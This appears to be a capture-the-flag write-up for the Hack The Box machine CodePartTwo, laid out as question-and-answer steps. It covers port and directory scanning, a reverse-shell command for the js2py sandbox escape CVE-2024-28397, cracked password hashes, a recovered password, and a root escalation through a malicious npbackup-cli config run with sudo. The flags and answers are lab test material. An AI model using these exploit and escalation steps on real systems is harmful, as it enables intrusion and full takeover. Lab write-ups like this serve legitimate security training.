# Hack The Box - Easy - CodePartTwo

## Enumeration

- Command: sudo nmap 10.129.232.59 -sT -sV -sC -p- -oN nmap-udp-scan.txt

- Command: gobuster dir -url http://10.129.232.59:8000 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -o gobuster-dir-scan.txt 2>/dev/null

- Command: sudo nmap 10.129.232.59 -sU -sV -sC --top-ports 1000 -oN nmap-udp-scan.txt

## How many open TCP ports are listening on CodePartTwo?

- Answer: 2

## What is the version of the js2py library being used by the application?

- Answer: 0.74

## Which CVE number corresponds to the sandbox escape vulnerability in js2py that the application uses.

- Answer: CVE-2024-28397

- Repository: https://github.com/L1337Xi/CVE-2024-28397-Exploit-Automation

- Command: python3 exploit.py -u http://10.129.232.59:8000/run_code -i 10.10.16.144 -p 4444

## What is the name of the database used by the application?

- Answer: users.db

## What is the recovered password for the user marco?

- Answer: sweetangelbabylove


1|marco|649c9d65a206a75f5abe509fe128bce5
2|app|a97588c0e2fa3a024876339e27aeb42e

## User Flag

- Answer: c2f84db6d47ee06f670c1b4056718c4a

## What is the full path to the backup utility that the marco user can run as root without a password?

- Answer: /usr/local/bin/npbackup-cli

## What is the full backup path defined in the npbackup configuration file found in marco’s home directory?

- Answer: /home/app/app

## Root Flag

- Repository: https://github.com/AliElKhatteb/npbackup-cli-priv-escalation

The malicious root shell config file is "root-shell.conf"

- Command ( TARGET ): sudo /usr/local/bin/npbackup-cli -c /tmp/root-shell.conf --backup

- Answer: ad5df98d2be36716ea2e9f7a354f26e8